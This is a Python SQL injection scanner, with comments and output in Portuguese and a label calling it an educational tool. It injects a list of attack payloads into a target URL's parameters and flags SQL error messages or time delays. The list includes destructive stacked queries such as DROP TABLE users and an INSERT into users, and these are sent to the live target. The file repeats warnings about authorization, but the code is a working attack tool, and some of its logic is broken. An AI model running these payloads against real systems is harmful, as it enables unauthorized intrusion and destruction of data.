#!/usr/bin/env python3
"""
Scanner de SQL Injection - FERRAMENTA EDUCACIONAL
Testa vulnerabilidades de SQL Injection em aplicações web

AVISO: Use apenas em sistemas que você tem autorização explícita para testar.
Testar sistemas sem autorização é ilegal e antiético.
"""

import requests
import sys
import argparse
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from concurrent.futures import ThreadPoolExecutor, as_completed
import time
import re

class Colors:
    """Cores para output no terminal"""
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

class SQLInjectionScanner:
    def __init__(self, url, threads=5, timeout=10):
        self.url = url
        self.threads = threads
        self.timeout = timeout
        self.vulnerabilities = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Payloads de SQL Injection comuns
        self.payloads = [
            # Basic SQL Injection
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "admin' --",
            "admin' #",
            "admin'/*",
            "' OR 1=1--",
            "' OR 1=1#",
            "' OR 1=1/*",
            "') OR '1'='1--",
            "') OR ('1'='1--",
            
            # Union-based
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT 1,2,3--",
            "' UNION SELECT user(),database(),version()--",
            
            # Boolean-based blind
            "' AND 1=1--",
            "' AND 1=2--",
            "' AND 'a'='a",
            "' AND 'a'='b",
            
            # Time-based blind
            "'; WAITFOR DELAY '00:00:05'--",
            "'; SELECT SLEEP(5)--",
            "'; SELECT pg_sleep(5)--",
            
            # Error-based
            "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))--",
            "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
            
            # Stacked queries
            "'; DROP TABLE users--",
            "'; INSERT INTO users VALUES('test','test')--",
            
            # Bypass filters
            "' OR '1'='1",
            "1' OR '1'='1",
            "1' OR '1'='1' --",
            "1' OR '1'='1' /*",
            "1' OR '1'='1' #",
        ]
        
        # Padrões de erro SQL comuns (principais)
        self.error_patterns = [
            # MySQL
            r"SQL syntax.*MySQL",
            r"Warning.*\Wmysql_",
            r"MySQLSyntaxErrorException",
            r"valid MySQL result",
            r"mysql_fetch",
            r"mysql_num_rows",
            r"mysql_query",
            r"mysql_error",
            r"mysqli_",
            
            # PostgreSQL
            r"PostgreSQL.*ERROR",
            r"Warning.*\Wpg_",
            r"PostgreSQL query failed",
            r"pg_query",
            r"pg_exec",
            r"pg_fetch",
            r"pg_connect",
            r"pg_error",
            
            # SQL Server
            r"Microsoft.*ODBC.*SQL Server",
            r"SQLServer JDBC Driver",
            r"\[SQL Server\]",
            r"ODBC SQL Server Driver",
            r"Warning.*\Wmssql_",
            r"Warning.*\Wsqlsrv_",
            
            # Oracle
            r"ORA-\d{5}",
            r"Oracle error",
            r"Oracle.*Driver",
            r"Warning.*\Woci_",
            r"Warning.*\Wora_",
            
            # SQLite
            r"SQLite.*error",
            r"SQLite3::",
            r"Warning.*\Wsqlite_",
            r"Warning.*\WSQLite3::",
            
            # Access
            r"ODBC Microsoft Access",
            r"Microsoft JET Database",
            r"Access Database Engine",
            
            # Outros
            r"SQLException",
            r"SQLSTATE\[",
            r"Warning.*\WPDO",
            r"Warning.*\Wpdo_",
            r"Unclosed quotation mark",
            r"quoted string not properly terminated",
            r"SQL command not properly ended",
        ]
    
    def extract_params(self, url):
        """Extrai parâmetros GET da URL"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        return params, parsed
    
    def test_payload(self, param_name, payload, method='GET', post_data=None):
        """Testa um payload específico em um parâmetro"""
        try:
            if method == 'GET':
                # Testa em parâmetros GET
                parsed = urlparse(self.url)
                params = parse_qs(parsed.query, keep_blank_values=True)
                
                # Testa cada parâmetro
                for param in params.keys():
                    test_params = params.copy()
                    test_params[param] = [payload]
                    new_query = urlencode(test_params, doseq=True)
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, new_query, parsed.fragment
                    ))
                    
                    start_time = time.time()
                    response = self.session.get(test_url, timeout=self.timeout, allow_redirects=False)
                    elapsed = time.time() - start_time
                    
                    # Verifica se é vulnerável
                    is_vulnerable, reason = self.check_vulnerability(response, payload, elapsed)
                    if is_vulnerable:
                        return (param, payload, method, test_url, reason, response.status_code)
            
            elif method == 'POST':
                # Testa em parâmetros POST
                if post_data:
                    test_data = post_data.copy()
                    for param in test_data.keys():
                        test_data[param] = payload
                        
                        start_time = time.time()
                        response = self.session.post(self.url, data=test_data, timeout=self.timeout, allow_redirects=False)
                        elapsed = time.time() - start_time
                        
                        is_vulnerable, reason = self.check_vulnerability(response, payload, elapsed)
                        if is_vulnerable:
                            return (param, payload, method, self.url, reason, response.status_code)
            
            return None
        except Exception as e:
            return None
    
    def check_vulnerability(self, response, payload, elapsed_time):
        """Verifica se a resposta indica vulnerabilidade"""
        response_text = response.text.lower()
        response_headers = str(response.headers).lower()
        
        # Verifica erros SQL na resposta
        for pattern in self.error_patterns:
            if re.search(pattern, response_text, re.IGNORECASE) or re.search(pattern, response_headers, re.IGNORECASE):
                return True, f"SQL Error detected: {pattern[:50]}"
        
        # Verifica time-based (resposta demorada)
        if elapsed_time > 4:  # Mais de 4 segundos pode indicar time-based injection
            return True, f"Time-based delay detected ({elapsed_time:.2f}s)"
        
        # Verifica diferença no tamanho da resposta (boolean-based)
        # Isso seria melhorado com uma requisição baseline
        
        return False, None
    
    def scan(self):
        """Executa o scan de SQL injection"""
        print(f"{Colors.BOLD}{Colors.RED}AVISO: Use apenas em sistemas autorizados!{Colors.RESET}\n")
        print(f"{Colors.BLUE}[*]{Colors.RESET} Iniciando scan de SQL Injection em {self.url}")
        print(f"{Colors.BLUE}[*]{Colors.RESET} Threads: {self.threads}")
        print(f"{Colors.BLUE}[*]{Colors.RESET} Total de payloads: {len(self.payloads)}\n")
        
        # Extrai parâmetros da URL
        params, parsed = self.extract_params(self.url)
        
        if not params:
            print(f"{Colors.YELLOW}[!]{Colors.RESET} Nenhum parâmetro GET encontrado na URL")
            print(f"{Colors.BLUE}[*]{Colors.RESET} Testando apenas a URL base...\n")
            params = {'id': ['1']}  # Adiciona um parâmetro de teste
        
        start_time = time.time()
        tested = 0
        total_tests = len(params) * len(self.payloads)
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            
            # Testa cada parâmetro com cada payload
            for param_name in params.keys():
                for payload in self.payloads:
                    future = executor.submit(self.test_payload, param_name, payload, 'GET')
                    futures.append(future)
            
            for future in as_completed(futures):
                tested += 1
                try:
                    result = future.result()
                    if result:
                        param, payload, method, url, reason, status = result
                        self.vulnerabilities.append(result)
                        self.print_vulnerability(param, payload, method, url, reason, status)
                except Exception as e:
                    pass
                
                if tested % 10 == 0:
                    elapsed = time.time() - start_time
                    rate = tested / elapsed if elapsed > 0 else 0
                    print(f"{Colors.BLUE}[*]{Colors.RESET} Progresso: {tested}/{total_tests} ({rate:.1f} req/s)", end='\r')
        
        elapsed = time.time() - start_time
        print(f"\n{Colors.GREEN}[+]{Colors.RESET} Scan completo!")
        print(f"{Colors.BLUE}[*]{Colors.RESET} Tempo total: {elapsed:.2f}s")
        print(f"{Colors.BLUE}[*]{Colors.RESET} Vulnerabilidades encontradas: {len(self.vulnerabilities)}")
        
        if not self.vulnerabilities:
            print(f"{Colors.GREEN}[+]{Colors.RESET} Nenhuma vulnerabilidade de SQL Injection detectada (mas isso não garante que o sistema está seguro!)")
    
    def print_vulnerability(self, param, payload, method, url, reason, status):
        """Imprime vulnerabilidade encontrada"""
        print(f"\n{Colors.RED}[!]{Colors.RESET} {Colors.BOLD}VULNERABILIDADE DETECTADA{Colors.RESET}")
        print(f"  {Colors.CYAN}Parâmetro:{Colors.RESET} {param}")
        print(f"  {Colors.CYAN}Método:{Colors.RESET} {method}")
        print(f"  {Colors.CYAN}Payload:{Colors.RESET} {payload}")
        print(f"  {Colors.CYAN}URL:{Colors.RESET} {url}")
        print(f"  {Colors.CYAN}Status:{Colors.RESET} {status}")
        print(f"  {Colors.CYAN}Razão:{Colors.RESET} {reason}")
        print()
    
    def save_results(self, filename='sql_injection_results.txt'):
        """Salva resultados em arquivo"""
        try:
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(f"Resultados do scan de SQL Injection em {self.url}\n")
                f.write("=" * 80 + "\n\n")
                f.write(f"AVISO: Use apenas em sistemas autorizados!\n\n")
                
                if not self.vulnerabilities:
                    f.write("Nenhuma vulnerabilidade detectada.\n")
                else:
                    for vuln in self.vulnerabilities:
                        param, payload, method, url, reason, status = vuln
                        f.write(f"[VULNERABILIDADE]\n")
                        f.write(f"Parâmetro: {param}\n")
                        f.write(f"Método: {method}\n")
                        f.write(f"Payload: {payload}\n")
                        f.write(f"URL: {url}\n")
                        f.write(f"Status: {status}\n")
                        f.write(f"Razão: {reason}\n")
                        f.write("-" * 80 + "\n\n")
            
            print(f"{Colors.GREEN}[+]{Colors.RESET} Resultados salvos em {filename}")
        except Exception as e:
            print(f"{Colors.RED}[-]{Colors.RESET} Erro ao salvar resultados: {e}")

def main():
    parser = argparse.ArgumentParser(
        description='Scanner de SQL Injection - FERRAMENTA EDUCACIONAL',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
AVISO IMPORTANTE:
Este script é uma ferramenta educacional para testar vulnerabilidades de SQL Injection.
Use APENAS em sistemas que você tem autorização explícita para testar.

Testar sistemas sem autorização é ILEGAL e pode resultar em:
- Ações criminais
- Processos judiciais
- Multas pesadas
- Prisão

Exemplos de uso (apenas em sistemas autorizados):
  python sql_injection_scanner.py "http://example.com/page.php?id=1"
  python sql_injection_scanner.py "http://example.com/search?q=test" -t 10
  python sql_injection_scanner.py "http://example.com/login" -o results.txt
        """
    )
    
    parser.add_argument('url', help='URL com parâmetros para testar (ex: http://example.com/page.php?id=1)')
    parser.add_argument(
        '-t', '--threads',
        type=int,
        default=5,
        help='Número de threads (padrão: 5)'
    )
    parser.add_argument(
        '--timeout',
        type=int,
        default=10,
        help='Timeout em segundos (padrão: 10)'
    )
    parser.add_argument(
        '-o', '--output',
        nargs='?',
        const='sql_injection_results.txt',
        help='Arquivo para salvar resultados (padrão: sql_injection_results.txt se -o usado sem argumento)'
    )
    
    args = parser.parse_args()
    
    # Valida URL
    parsed = urlparse(args.url)
    if not parsed.scheme or not parsed.netloc:
        print(f"{Colors.RED}[-]{Colors.RESET} URL inválida. Use formato: http://example.com/page.php?id=1")
        sys.exit(1)
    
    # Aviso de uso ético
    print(f"\n{Colors.BOLD}{Colors.RED}{'='*80}{Colors.RESET}")
    print(f"{Colors.BOLD}{Colors.RED}AVISO: FERRAMENTA EDUCACIONAL{Colors.RESET}")
    print(f"{Colors.BOLD}{Colors.RED}{'='*80}{Colors.RESET}")
    print(f"{Colors.YELLOW}Use apenas em sistemas que você tem AUTORIZAÇÃO para testar.{Colors.RESET}")
    print(f"{Colors.YELLOW}Testar sistemas sem autorização é ILEGAL.{Colors.RESET}\n")
    
    response = input(f"{Colors.CYAN}Você tem autorização para testar este sistema? (sim/não): {Colors.RESET}")
    if response.lower() not in ['sim', 's', 'yes', 'y']:
        print(f"{Colors.RED}[-]{Colors.RESET} Scan cancelado. Use apenas em sistemas autorizados!")
        sys.exit(0)
    
    # Cria scanner
    scanner = SQLInjectionScanner(args.url, args.threads, args.timeout)
    
    # Executa scan
    try:
        scanner.scan()
        
        # Salva resultados se solicitado
        if args.output is not None:
            scanner.save_results(args.output)
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}[!]{Colors.RESET} Scan interrompido pelo usuário")
        if args.output is not None and scanner.vulnerabilities:
            scanner.save_results(args.output)
        sys.exit(0)

if __name__ == '__main__':
    main()

